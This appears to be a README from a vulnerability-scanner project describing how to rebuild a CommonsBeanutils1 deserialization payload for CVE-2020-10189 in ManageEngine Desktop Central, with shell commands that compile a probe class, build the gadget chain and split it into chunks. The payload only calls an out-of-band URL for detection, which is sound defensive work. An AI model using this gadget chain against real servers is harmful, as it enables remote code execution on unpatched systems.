# CVE-2020-10189 gadget sources

The `build-upload` step of `tests/vulnerabilities/manageengine/CVE-2020-10189.yaml`
embeds a CommonsBeanutils1 stream as four hex chunks around the OOB URL. These
files regenerate it. They are not used by the mock image.

* `NoctisProbe.java` — the translet. Its `<clinit>` only does
  `new java.net.URL(<oob_url>).openStream().close()`.
* `Gen.java` — builds `PriorityQueue(BeanComparator("outputProperties"))` holding
  a `TemplatesImpl` whose `_bytecodes` is that class, and serializes it.
* `split.py` — cuts the result into the chunks pasted in the feed.

```sh
# jars: commons-beanutils 1.8.3 (BeanComparator UID cf8e0182fe4ef17e, the one
# Desktop Central's 1.8.x ships), commons-collections 3.1, commons-logging 1.1.1
CP=commons-beanutils-1.8.3.jar:commons-collections-3.1.jar:commons-logging-1.1.1.jar
X="--add-exports java.xml/com.sun.org.apache.xalan.internal.xsltc=ALL-UNNAMED \
   --add-exports java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime=ALL-UNNAMED \
   --add-exports java.xml/com.sun.org.apache.xml.internal.dtm=ALL-UNNAMED \
   --add-exports java.xml/com.sun.org.apache.xml.internal.serializer=ALL-UNNAMED \
   --add-exports java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED"
javac -g:none $X NoctisProbe.java
# javac 9+ refuses --add-exports with --release 8: patch the class to major 50
# (Java 6) — it uses no newer bytecode, so any JRE Desktop Central bundled loads it.
python3 -c "b=bytearray(open('NoctisProbe.class','rb').read()); b[6:8]=(50).to_bytes(2,'big'); open('NoctisProbe.class','wb').write(b)"
javac $X -cp $CP Gen.java
java --add-opens java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED \
     --add-opens java.base/java.util=ALL-UNNAMED -cp $CP:. Gen NoctisProbe.class payload.bin
python3 split.py payload.bin NoctisProbe.class
```

Checked by deserializing the stream the feed sends (captured from the mock with
`MOCK_DUMP_DIR`) in a real JVM with these jars on the classpath
(`-Djdk.xml.enableTemplatesImplDeserialization=true` and
`--add-exports …xsltc.runtime=ALL-UNNAMED` are only needed on JDK 9+/21; JDK 8,
which Desktop Central runs, has neither restriction): the JVM fetched the OOB URL.
